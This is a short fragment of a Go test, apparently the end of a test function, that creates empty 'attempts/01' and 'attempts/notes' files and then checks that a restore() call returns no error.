	write(t, filepath.Join(attempts, "01"), "")
	write(t, filepath.Join(attempts, "notes"), "")
	if err := restore(); err != nil {
		t.Error(err)
	}
}
